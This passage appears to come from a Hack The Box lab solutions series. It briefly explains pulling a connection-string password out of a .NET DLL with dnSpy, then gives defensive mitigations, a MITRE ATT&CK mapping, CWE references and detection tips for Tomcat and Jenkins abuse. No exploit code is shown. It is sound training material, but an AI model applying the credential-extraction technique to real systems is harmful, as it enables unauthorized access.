All we have to do is to take the password value and remove the strings.
Method 2: we will use dnSpy .NET reverse engineering tool (C→tools):
We open the dll file in dnSpy:

Then we go to MultimasterAPI.all→
Multimaster.Controllers→ColleagueConrtroller, and we look for the connection
string.

[img: Figure 123.1 — Lab execution and output verification (Page 123)]
Figure 123.1 — Lab execution and output verification (Page 123)

[img: Figure 123.2 — Lab execution and output verification (Page 123)]
Figure 123.2 — Lab execution and output verification (Page 123)

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

- Principle of Least Privilege (PoLP): Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).

- Input Validation & Parameterization: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.

- Network Boundary Segmentation: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.

- Telemetry & Threat Detection: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |

| Primary Tactic | Enterprise Penetration Testing & Adversary Simulation |

| Mitre Techniques | T1190, T1212, T1505.003 |

| Common Weakness Enumerations | CWE-20, CWE-284, CWE-306 |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |

| T1190 | Exploit Public-Facing Application | Initial Access | Targeting vulnerable software packages (Tomcat, Jenkins, Splunk, Drupal) |

| T1212 | Exploitation for Credential Access | Credential Access | Extracting plain-text configuration passwords and cryptographic keys |

| T1505.003 | Server Software Component: Web Shell | Persistence | Deploying WAR files or plugins containing web shells |

### Identified Common Weakness Enumerations (CWE)

- [CWE-20 : Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)

- [CWE-284 : Improper Access Control](https://cwe.mitre.org/data/definitions/284.html)

- [CWE-306 : Missing Authentication for Critical Function](https://cwe.mitre.org/data/definitions/306.html)

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Monitor application managers (e.g., Tomcat `/manager/html`, Jenkins `/script`) for external IP access and unauthorized deployments.

- Alert on unauthorized WAR or JAR package deployments via application container logs.

- Enforce strict role-based access control (RBAC) and mandatory multi-factor authentication (MFA) on enterprise administrative dashboards.

## Authoritative References & Recommended Reading

- [HTB Academy: Attacking Common Applications](https://academy.hackthebox.com/module/113) — Official Hack The Box curriculum track

- [Exploit-DB Applications Archive](https://www.exploit-db.com/) — Verified exploit database for common enterprise applications

- [Apache Tomcat Security Advisories](https://tomcat.apache.org/security.html) — Official vulnerabilities and patch releases

- [Jenkins Security Bulletins](https://www.jenkins.io/security/advisories/) — Advisories and remediation guidelines

 Fast Lab Solutions & Flags Summary Cheatsheet Component 

Exercise Summary

### Questions & Targets Summary

        Quick reference table of questions, target commands, and checkpoints covered in this module.
      

0 Questions

| Page / # | Lab Question | Flag / Answer | Walkthrough |

 Bottom Series Next/Previous Controls 

← Previous in series HTB Labs: Part 10 - Attacking Common Services - Full Solutions
Next in series → HTB Labs: Part 12 - Active Directory Enumeration & Attacks - Full Solutions
